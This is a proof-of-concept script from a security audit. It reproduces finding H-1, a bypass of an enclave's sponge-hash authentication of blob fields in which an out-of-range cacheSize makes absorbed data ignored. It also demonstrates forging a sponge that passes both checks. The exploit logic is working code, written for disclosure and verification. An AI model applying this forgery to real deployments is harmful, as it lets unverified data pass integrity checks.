// Reproduction for finding H-1: the enclave's blob-field authentication can be bypassed by an
// out-of-range `cacheSize` in the caller-supplied Poseidon2 sponge state.
//
// Runs the REAL @aztec/blob-lib SpongeBlob against the two checks the enclave performs in
// yarn-project/tee-enclave/src/verify_and_decode_tx_effects.ts:
//
//   A. verifyPreviousBlockEndSponge:      previousBlockEndSpongeBlob.clone().squeeze() === previousBlockHeader.spongeBlobHash
//   B. verifyAndDecodeBlockBlobFields:    clone().absorb(blockBlobFields).squeeze()    === txBlockHeader.spongeBlobHash
//
// With cacheSize = 0xFFFFFFFF the absorbed fields are written to string properties instead of
// array elements, `cacheSize == cache.length` never becomes true again, the sponge never duplexes,
// and B computes exactly the same value as A — for ANY blockBlobFields.
//
// Usage (from a workspace that resolves @aztec/blob-lib + @aztec/bb.js, e.g. yarn-project):
//   node security-audit/repro/sponge_bypass.mjs

import { SpongeBlob, Poseidon2Sponge } from '@aztec/blob-lib';
import { Fr } from '@aztec/foundation/curves/bn254';
import { Barretenberg, BackendType } from '@aztec/bb.js';

await Barretenberg.initSingleton({ backend: BackendType.Wasm, threads: 1, skipSrsInit: true });

const CACHE = () => [new Fr(11n), new Fr(22n), new Fr(33n)];
const STATE = () => [new Fr(1n), new Fr(2n), new Fr(3n), new Fr(4n)];
const mk = (cacheSize, numAbsorbed = 0) =>
  new SpongeBlob(new Poseidon2Sponge(CACHE(), STATE(), cacheSize, false), numAbsorbed);

async function squeezeOf(sponge) {
  return (await sponge.clone().squeeze()).toString();
}
async function absorbThenSqueeze(sponge, n, base) {
  const s = sponge.clone();
  await s.absorb(Array.from({ length: n }, (_, i) => new Fr(base + BigInt(i))));
  return (await s.squeeze()).toString();
}

console.log('=== 1. cacheSize sweep: does absorbing blob fields change the sponge hash? ===\n');
for (const cs of [0, 1, 2, 3, 4, 5, 100, 65535, 2 ** 31, 2 ** 32 - 2, 2 ** 32 - 1]) {
  let a, b;
  try { a = await squeezeOf(mk(cs)); } catch (e) { a = 'ERR ' + e.message.slice(0, 40); }
  try { b = await absorbThenSqueeze(mk(cs), 8, 1000n); } catch (e) { b = 'ERR ' + e.message.slice(0, 40); }
  const bypass = a === b && !a.startsWith('ERR');
  console.log(
    `cacheSize=${String(cs).padStart(12)}  A=${a.slice(0, 12)}  B=${b.slice(0, 12)}  ` +
      `${bypass ? 'BYPASS: blob fields ignored' : 'ok'}`,
  );
}

console.log('\n=== 2. The practical attack: flip one integer on a genuine sponge ===\n');
// A genuine end-of-block sponge with cacheSize === 3 (true for ~1 block end in 3). Public data.
const genuine = mk(3, 30);
const H = await squeezeOf(genuine);
console.log(`genuine  (cacheSize=3)          squeeze = ${H}`);

// The attacker changes cacheSize 3 -> 0xFFFFFFFF and nothing else. performDuplex clamps its loop to
// cache.length, so check A still passes byte for byte — no Poseidon inversion needed.
const forged = mk(0xffffffff, 0);
const HF = await squeezeOf(forged);
console.log(`forged   (cacheSize=0xFFFFFFFF) squeeze = ${HF}`);
console.log(`check A still passes: ${HF === H}\n`);

for (const [label, n, base] of [
  ['fabricated stream #1', 500, 7n],
  ['fabricated stream #2', 1234, 999n],
  ['fabricated stream #3', 4096, 123456n],
]) {
  const got = await absorbThenSqueeze(forged, n, base);
  console.log(`  ${label.padEnd(22)} (${String(n).padStart(4)} fields) -> check B value = ${got.slice(0, 18)}...  equals A: ${got === H}`);
}

console.log(
  '\nBoth checks collapse to one value, so `blockBlobFields` is unconstrained.\n' +
    'The remaining gate is that the two block headers must be real archive members with equal\n' +
    'spongeBlobHash. Every real block appends 6 (or 7) block-end fields, so that does not happen\n' +
    'today — see H-1 in the report.\n',
);
process.exit(0);
